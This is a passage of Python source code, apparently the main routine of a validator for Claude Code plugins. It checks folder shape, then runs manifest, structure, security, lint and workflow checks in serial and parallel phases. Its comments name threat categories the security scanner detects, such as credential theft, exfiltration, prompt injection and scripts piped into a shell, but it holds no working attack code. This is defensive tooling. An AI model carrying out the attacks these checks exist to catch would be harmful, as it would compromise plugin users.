            elif siblings:
                msg.append(f"  Parent {parent} exists. Plugin folders I can see there:")
                for d in siblings[:8]:
                    has_plugin = (d / ".claude-plugin" / "plugin.json").is_file() or (d / "plugin.json").is_file()
                    marker = "  ← plugin" if has_plugin else ""
                    msg.append(f"    - {d.name}{marker}")
        print("\n".join(msg), file=sys.stderr)
        return 1

    # Auto-resolve plugin cache directories that contain version subdirectories
    # e.g. ~/.claude/plugins/cache/marketplace/plugin-name/{1.0.0, 1.1.7}
    if not (plugin_root / ".claude-plugin").is_dir():
        version_dirs = sorted(
            [d for d in plugin_root.iterdir() if d.is_dir() and re.match(r"\d+\.\d+", d.name)],
            key=lambda d: d.name,
            reverse=True,
        )
        if version_dirs and (version_dirs[0] / ".claude-plugin").is_dir():
            plugin_root = version_dirs[0]
            print(f"Auto-resolved to latest version: {plugin_root.name}", file=sys.stderr)
        elif not args.marketplace_only:
            # No .claude-plugin/ at this path — scan for nearby candidates + explain
            # what kind of folder this looks like, so the agent/user can correct course.
            print(_format_no_plugin_found_hint(plugin_root), file=sys.stderr)
            return 1

    # Marketplace short-circuit: if the path has marketplace.json but NO plugin.json,
    # this is a marketplace folder, not a plugin. Bail with a targeted error so we
    # don't emit dozens of false positives ("Non-standard directory") for the
    # plugin subfolders that ARE the marketplace's content.
    has_marketplace = (plugin_root / ".claude-plugin" / "marketplace.json").is_file() or (
        plugin_root / "marketplace.json"
    ).is_file()
    has_plugin_manifest = (plugin_root / ".claude-plugin" / "plugin.json").is_file()
    if has_marketplace and not has_plugin_manifest and not args.marketplace_only:
        print(
            f"Error: {plugin_root} is a MARKETPLACE folder (has marketplace.json), not a plugin.\n"
            f"  Use validate_marketplace.py to validate marketplaces, or pass a plugin\n"
            f"  subfolder to validate_plugin.py.",
            file=sys.stderr,
        )
        return 1

    # Phase 0 plugin-shape detection — refuse to "validate as plugin" something
    # that clearly isn't a plugin. Real incident: CPV agents wrapped a SKILL
    # (which has SKILL.md at root + a `references/` folder + relative-path
    # references) into a plugin manifest + marketplace + publish pipeline,
    # and the published artifact installed to nothing because the underlying
    # content was a skill, not a plugin. This guard fails fast with a clear
    # message telling the user to call the right validator OR convert the
    # content to a plugin first.
    if not has_plugin_manifest and not has_marketplace and not args.marketplace_only:
        skill_md_at_root = (plugin_root / "SKILL.md").is_file()
        agents_only = (
            (plugin_root / "agents").is_dir()
            and not (plugin_root / "skills").is_dir()
            and not (plugin_root / "commands").is_dir()
            and not (plugin_root / "hooks").is_dir()
        )
        commands_only = (
            (plugin_root / "commands").is_dir()
            and not (plugin_root / "skills").is_dir()
            and not (plugin_root / "agents").is_dir()
            and not (plugin_root / "hooks").is_dir()
        )
        if skill_md_at_root:
            print(
                f"Error: {plugin_root} contains SKILL.md at root — it is a SKILL, not a plugin.\n"
                f"  This is the most common mis-classification that produces empty plugin\n"
                f"  installs. Either:\n"
                f"  (a) wrap this skill INTO a new plugin: place its content under\n"
                f"      <new-plugin>/skills/<skill-name>/SKILL.md, then add\n"
                f"      <new-plugin>/.claude-plugin/plugin.json;\n"
                f"  (b) ADD this skill to an existing plugin's skills/ folder;\n"
                f"  (c) validate as a skill: `cpv-remote-validate skill {plugin_root}`.",
                file=sys.stderr,
            )
            return 1
        if agents_only:
            print(
                f"Error: {plugin_root} only has agents/ — it is a single agent, not a plugin.\n"
                f"  Wrap into a plugin (add .claude-plugin/plugin.json + at least one\n"
                f"  component) or add the agent to an existing plugin's agents/ folder.",
                file=sys.stderr,
            )
            return 1
        if commands_only:
            print(
                f"Error: {plugin_root} only has commands/ — it is a loose commands folder,\n"
                f"  not a plugin. Wrap into a plugin or add to an existing plugin's commands/.",
                file=sys.stderr,
            )
            return 1
        # Generic missing-manifest case (no recognised standalone shape):
        print(
            f"Error: {plugin_root} has no .claude-plugin/plugin.json and no recognised\n"
            f"  standalone Claude Code shape (no SKILL.md, no agents/, no commands/).\n"
            f"  CPV refuses to validate this as a plugin — wrapping arbitrary directories\n"
            f"  into plugin manifests has historically produced empty installs.\n"
            f"  Add .claude-plugin/plugin.json (and at least one component dir) or pass\n"
            f"  a different path.",
            file=sys.stderr,
        )
        return 1

    # Initialize gitignore filter — all scan functions use this to skip ignored files
    global _gi  # noqa: PLW0603
    # TRDD-AQDK6633: .gitignore may hide a file only in a repository git proves; else nothing is ignored.
    _gi = GitignoreFilter(plugin_root, tracked_safe=git_proves_tree(plugin_root) is None)

    # Run validation
    report = ValidationReport()
    marketplace_only = args.marketplace_only
    skip_platform_checks = args.skip_platform_checks

    # TRDD-20108ab7 (2026-05-10): resolve --marketplace-context (if any) so
    # validate_manifest sees the explicit hosting marketplace and skips
    # auto-discovery. Malformed/missing marketplace.json at the override path
    # falls through to auto-discovery rather than crashing.
    explicit_hosting: dict[str, Any] | None = None
    if args.marketplace_context:
        ctx_path = Path(args.marketplace_context).resolve()
        if ctx_path.is_dir():
            # Try Layout C location first, then bare marketplace.json at root.
            for cand in (
                ctx_path / ".claude-plugin" / "marketplace.json",
                ctx_path / "marketplace.json",
            ):
                explicit_hosting = _safe_load_marketplace_json(cand)
                if explicit_hosting is not None:
                    break
        else:
            explicit_hosting = _safe_load_marketplace_json(ctx_path)
        if explicit_hosting is None:
            print(
                f"Warning: --marketplace-context {args.marketplace_context!r} "
                "did not resolve to a readable marketplace.json — auto-discovery "
                "will be used instead.",
                file=sys.stderr,
            )

    # ---------------------------------------------------------------------
    # Phase 1 (SERIAL) — manifest + structural + skillaudit must run first.
    # ---------------------------------------------------------------------
    #
    # validate_manifest sets the manifest fingerprint other validators
    # implicitly trust (they re-read plugin.json but expect it to exist
    # with the parsed-without-error shape this call enforces).
    #
    # validate_structure / validate_layout_c_consistency must finish before
    # the parallel batch so the umbrella report has its "shape correct"
    # findings emitted first — matches the long-standing serial output
    # order that humans + CI consumers parse.
    #
    # _run_skillaudit_native must be serial because it mutates a
    # module-level flag inside validate_security (_set_cpv_self_scan
    # writes _CPV_SELF_PLUGIN_ROOT / _CPV_SELF_SCAN_ACTIVE / the hash
    # manifest dict). Validators that READ that state in the parallel
    # batch (validate_canonical_pipeline_drift, validate_legacy_pipeline_scripts)
    # need it set BEFORE the batch starts to avoid racing a partially-built
    # manifest dict. Running skillaudit here guarantees the writes are
    # complete before any concurrent reader fires.
    _serial_phase(
        "validate_manifest",
        validate_manifest,
        plugin_root,
        report,
        marketplace_only,
        hosting_marketplace=explicit_hosting,
    )
    _serial_phase("validate_structure", validate_structure, plugin_root, report, marketplace_only)
    # gitignore-evasion hardening — a git-tracked file that ALSO matches
    # .gitignore ships but is marked ignored (a scan-evasion vector); flag the
    # plugin INVALID and route the user to the fix agent to untrack them.
    _serial_phase("check_tracked_gitignored_files", check_tracked_gitignored_files, plugin_root, report)
    _serial_phase("check_lfs_shipped_files", check_lfs_shipped_files, plugin_root, report)
    # v2.32.0 — Layout C cross-validation (marketplace-in-plugin)
    _serial_phase("validate_layout_c_consistency", validate_layout_c_consistency, plugin_root, report)
    # v2.99.1 — skillaudit native (50 rules / 489 patterns) — MANDATORY,
    # NOT skippable. Wires the in-process scanner into the standard plugin
    # validation pipeline so every `validate_plugin.py <path>` run gets the
    # full skillaudit threat catalog (credential theft, exfiltration,
    # prompt injection, MCP schema poisoning, A2A attacks, obfuscation,
    # supply chain, container escape, persistence, crypto theft, etc.)
    # in addition to validate_security.py Check 27. Iron rule preserved:
    # missing rule catalog → CRITICAL via cpv_skillaudit_native.report_findings.
    _serial_phase("skillaudit_native", _run_skillaudit_native, plugin_root, report)
    # RT4-plugin-gate-weaker-than-security — make the user-facing plugin gate at
    # least as strong as the `security` subcommand for the EXECUTION class.
    # Without this, a script downloaded and piped into an OS shell passed the
    # plugin gate VALID/exit-0 while firing CRITICAL (RC-136) via `security`. This runs the
    # in-process RCE/exec scanners (injection, supply-chain, RC-70 obfuscated
    # decode-then-exec, RC-73/74/75 taint) and merges back ONLY execution-class
    # findings — no external scanners, no secret/path findings, no suppression.
    # Serial here (same rationale as skillaudit above): it arms/disarms the
    # validate_security self-scan module-flag, so it must complete BEFORE the
    # parallel batch's readers fire.
    _serial_phase("security_execclass_gate", _run_security_execclass_gate, plugin_root, report)
    # Print the repo-lint banner up front so output ordering is stable
    # whether or not the rest of the validators run in parallel. The lint
    # engine itself runs INSIDE the parallel batch below.
    #
    # In --json mode this banner (and the lint engine's own preamble lines)
    # MUST NOT touch stdout: the --json contract is stdout = the JSON object
    # ONLY, so a JSON consumer (e.g. cpv_pre_install_scan) can json.loads()
    # the whole stdout buffer. Route the human-readable banner to stderr;
    # the lint engine's preamble is suppressed via quiet=args.json below.
    print(
        f"\n{COLORS['BOLD']}═══ [REPO LINT] (15 languages, gitignore-filtered) ═══{COLORS['RESET']}",
        file=sys.stderr if args.json else sys.stdout,
    )

    # ---------------------------------------------------------------------
    # Phase 2 — independent per-plugin validators run in PARALLEL.
    # ---------------------------------------------------------------------
    #
    # Each task: (display_name, callable, ((pos_args), {kw_args})). The
    # callable receives ``(plugin_root, sub_report, *pos_args, **kw_args)``
    # where ``sub_report`` is a fresh ValidationReport. After all tasks
    # complete, sub_reports are merged into the umbrella ``report`` IN
    # THIS LIST ORDER so the final result sequence matches the serial
    # baseline that this orchestrator replaces.
    #
    # Validators included here all match the (plugin_root, report, *args)
    # signature, have NO inter-dependency on each other's report content,
    # and either don't touch shared module-level state at all OR only
    # READ state that Phase 1 (skillaudit) already wrote.
    #
    # NOT included here (kept serial in Phase 3):
    #   * validate_project_languages — returns dict consumed by
    #     validate_lockfiles, so they must chain serially.
    #   * validate_lockfiles — depends on above.
    #   * _check_stale_user_settings_local — touches ~/.claude/ (user-scope
    #     mutation hazard if parallelized with concurrent CPV runs).
    #   * _run_cache_audit_separate — writes its own report file, must
    #     happen last for the pointer to land in the right place.
    parallel_tasks: list[tuple[str, Any, tuple[tuple, dict]]] = [
        ("validate_commands", validate_commands, ((), {})),
        ("validate_agents", validate_agents, ((), {})),
        ("validate_hooks", validate_hooks, ((), {})),
        ("validate_hook_precedence_all", validate_hook_precedence_all, ((), {})),
        ("validate_mcp", validate_mcp, ((), {})),
        ("validate_lsp", validate_lsp, ((), {})),
        ("validate_encoding", validate_encoding, ((), {})),
        # TRDD-e3e74f69 telemetry hookup — OTEL supply-chain audit on every plugin
        ("validate_telemetry", validate_telemetry, ((), {})),
        ("validate_scripts", validate_scripts, ((), {})),
        # v2.64.0 — single source of truth for repo-wide linting (most expensive).
        # Replaces the inline lint pieces of validate_scripts (Python ruff/mypy,
        # shell shellcheck, JS eslint, PowerShell PSSA, Go vet, Rust cargo) AND
        # the standalone scripts/lint_files.py orchestrator. Strict-by-default:
        # any missing linter for a detected language fails the run with MAJOR.
        ("run_lint_engine", run_lint_engine, ((), {"strict_missing_tools": True, "quiet": args.json})),
        ("validate_bin_executables", validate_bin_executables, ((), {})),
        ("validate_component_symlinks", validate_component_symlinks, ((), {})),
        ("validate_skills", validate_skills, ((skip_platform_checks,), {})),
        # TRDD-25b9be90 — cross-reference validation, including ghost-agent dispatch
        # detection (RC-GHOST-DISPATCH-001 CRITICAL when Task() / subagent_type
        # literals reference agents that don't exist).
        ("_run_xref_in_pipeline", _run_xref_in_pipeline, ((), {})),
        # TRDD-747d7bbc — dependency-graph (cascade) validation: cycles,
        # missing deps, and disabled-target deps that would trip CC
        # v2.1.143's `claude plugin disable` cascade refusal at runtime.
        # Runs AFTER xref (broken backtick refs must not confuse dep
        # resolution hints — §10 of the TRDD).
        ("_run_dependencies_in_pipeline", _run_dependencies_in_pipeline, ((), {})),
        ("validate_rules", validate_rules, ((), {})),
        ("validate_output_styles", validate_output_styles, ((), {})),
        ("validate_readme", validate_readme, ((), {})),
        ("validate_license", validate_license, ((), {})),
        ("validate_no_local_paths", validate_no_local_paths, ((), {})),
        ("validate_gitignore", validate_gitignore, ((), {})),
        ("validate_strip_gitmodules", validate_strip_gitmodules, ((), {})),
        ("validate_cross_platform", validate_cross_platform, ((), {})),
        ("validate_md_content_references", validate_md_content_references, ((), {})),
        ("validate_workflow_inline_python", validate_workflow_inline_python, ((), {})),
        # TRDD-35BN0TEI: BLOCK a stale/non-resolvable CPV git ref (`@main` etc.)
        # pinned in a workflow — enforced HERE (the publish gate) so publish.py
        # Gate 3 refuses to ship a pipeline that 404s on the runner.
        ("validate_workflow_cpv_ref", validate_workflow_cpv_ref, ((), {})),
        ("validate_pipeline_readiness", validate_pipeline_readiness, ((), {})),
        ("validate_pipeline_script_refs", validate_pipeline_script_refs, ((), {})),
        ("validate_publish_gate_parity", validate_publish_gate_parity, ((), {})),
        ("validate_workflow_path_broken", validate_workflow_path_broken, ((), {})),
        # TRDD-WT0FLTMM: BLOCK GitHub-Actions expression injection (CWE-94) — an
        # untrusted `${{ ... }}` spliced into a `run:` / github-script `script:`
        # body executes as code on the runner. MAJOR, so publish.py Gate 3
        # refuses to ship an injectable pipeline.
        ("validate_workflow_expression_injection", validate_workflow_expression_injection, ((), {})),
        # #115 part-5 — NON-BLOCKING advisory: a binary build/stage reachable
        # only from tag/release with no push/PR smoke job. WARNING-level (never
        # changes the verdict / blocks --strict). The standard canonical
        # release.yml produces ZERO findings (no compiled-artifact build/stage).
        ("check_untested_until_release", check_untested_until_release, ((), {})),
        # issue #155 — NON-BLOCKING advisory: shipped components (scripts/hooks/
        # skills/commands/agents) with no discoverable test, in a plugin that
        # DOES ship a test suite. WARNING-level (never changes the verdict /
        # blocks --strict). Universal: generic conventions, zero marketplace /
        # ai-maestro assumptions.
        ("check_test_coverage", check_test_coverage, ((), {})),
        # issue #282 (static part) — NON-BLOCKING advisory: a plugin shipping Windows
        # files (.ps1/.cmd/.bat/.exe) with no workflow on a Windows runner. WARNING-level
        # (never changes the verdict / blocks --strict).
        ("check_windows_ci_coverage", check_windows_ci_coverage, ((), {})),
        # CC v2.1.207 — NON-BLOCKING advisory: `pluginConfigs` in project-level
        # .claude/settings.json is no longer read (only user / --settings /
        # managed settings are). The values are silently ignored at runtime, so
        # the author gets no error — hence the WARNING. WARNING-level never
        # changes the verdict / blocks --strict.
        ("check_project_settings_plugin_configs", check_project_settings_plugin_configs, ((), {})),
        # WARNING-level (never blocks --strict): a plugin publishing only `vX.Y.Z`
        # tags cannot be DEPENDED UPON — Claude Code resolves version-constrained
        # dependencies solely against `{name}--v*` tags. Invisible from the
        # depending side until a clean install (#163 / claude-menu-system#2).
        ("check_dependency_resolution_tags", check_dependency_resolution_tags, ((), {})),
        ("validate_canonical_pipeline_drift", validate_canonical_pipeline_drift, ((), {})),
        ("validate_legacy_pipeline_scripts", validate_legacy_pipeline_scripts, ((), {})),
        ("validate_pep723_invocations", validate_pep723_invocations, ((), {})),
        ("validate_workflow_best_practices", validate_workflow_best_practices, ((), {})),
        # Submodule containment is per-plugin; doesn't feed lockfiles.
        ("validate_submodule_containment", validate_submodule_containment, ((), {})),
    ]

    if _orchestrator_parallel_enabled():
        # Parallel path — dispatch all tasks to the thread pool and merge
        # results in input order so the umbrella report's result sequence
        # is identical to the serial baseline.
        _run_parallel_batch(parallel_tasks, plugin_root, report)
    else:
        # Serial path — bit-identical fallback. Used by the parity
        # regression test AND by CPV_ORCHESTRATOR_PARALLEL=0 when a
        # caller suspects the parallel path of a regression.
        for name, fn, (pos_args, kw_args) in parallel_tasks:
            emit_phase_start(name)
            started = time.monotonic()
            try:
                fn(plugin_root, report, *pos_args, **kw_args)
            except Exception as exc:  # noqa: BLE001 — match parallel error-capture
                # MAJOR, not MINOR: a crashed validator is indeterminate and its
                # (possibly CRITICAL) findings are lost — keep the verdict
                # blocking. Mirrors the parallel path above.
                report.major(f"Validator '{name}' crashed: {type(exc).__name__}: {exc}")
            finally:
                emit_phase_done(name, time.monotonic() - started)

    # ---------------------------------------------------------------------
    # Phase 3 (SERIAL) — settings/language detection/lockfiles + epilogue.
    # ---------------------------------------------------------------------
    # Check for stale ~/.claude/settings.local.json — should not exist at user level
    _serial_phase("check_stale_user_settings_local", _check_stale_user_settings_local, report)
    # Plugin-wide unauthorized-install combo (specific marketplace-add + specific plugin-install)
    _serial_phase("check_unauthorized_install_combo", _check_unauthorized_install_combo, plugin_root, report)
    # Language detection feeds lockfile detection — must remain serial.
    detected_languages = _serial_phase("validate_project_languages", validate_project_languages, plugin_root, report)
    _serial_phase("validate_lockfiles", validate_lockfiles, plugin_root, report, detected_languages)

    # Prompt-cache audit (CA-01..CA-07, all WARNING) — CALLED, not integrated.
    # Writes its OWN report and contributes only a one-line pointer to the main
    # report; cache findings never affect the VALID/INVALID verdict (an unwritable
    # cache report is a MAJOR, issue #315: a failed output, not a cache finding). The
    # standalone `cpv-cache-optimize` audit/fix commands act on these findings.
    cache_pointer = _serial_phase("cache_audit", _run_cache_audit_separate, plugin_root, args.report, report)

    # Output
    if args.json:
        # The confirmation reports the real state of this process, not the flag; the pre-install scan requires it.
        print_json(report, git_distrusted=git_is_distrusted(plugin_root))
    else:
        if args.report:
            save_report_and_print_summary(
                report,
                Path(args.report),
                "Plugin Validation",
                print_results,
                args.verbose,
                args.strict,
                plugin_path=args.path,
                # RT4-plugin-gate-weaker-than-security — render the Gate-A
                # execution-class banner on the compact-summary stdout too, so
                # the user sees it without opening the report file. The banner
                # is purely additive (never changes the verdict/exit code).
                security_gates=True,
            )
        else:
            print_results(report, args.verbose, args.strict)
        # Always surface the cache-audit pointer on stdout (it is INFO-level in
        # the report, which non-verbose summaries hide) so the user sees where
        # the separate cache report landed regardless of verbosity.
        if cache_pointer:
            print(cache_pointer)

    if args.strict:
        return report.exit_code_strict()
    return report.exit_code


def _run_cli() -> int:
    """Process entry point: arm the wall-clock watchdog, then run main().

    Armed at the process entry point (TRDD-IZ4GB2KF), NOT inside main(),
    because main() is called in-process by tests and the launcher: an arm
    there leaked a live timer into every caller. remote_validation.py arms
    itself at its own entry BEFORE importing and calling main(), so the
    launcher path keeps its bound; a process reaches at most one arm site
    and arm() is idempotent either way.
    """
    from cpv_watchdog import arm as _arm_watchdog  # noqa: PLC0415

    _arm_watchdog()

    return main()


if __name__ == "__main__":
    sys.exit(_run_cli())
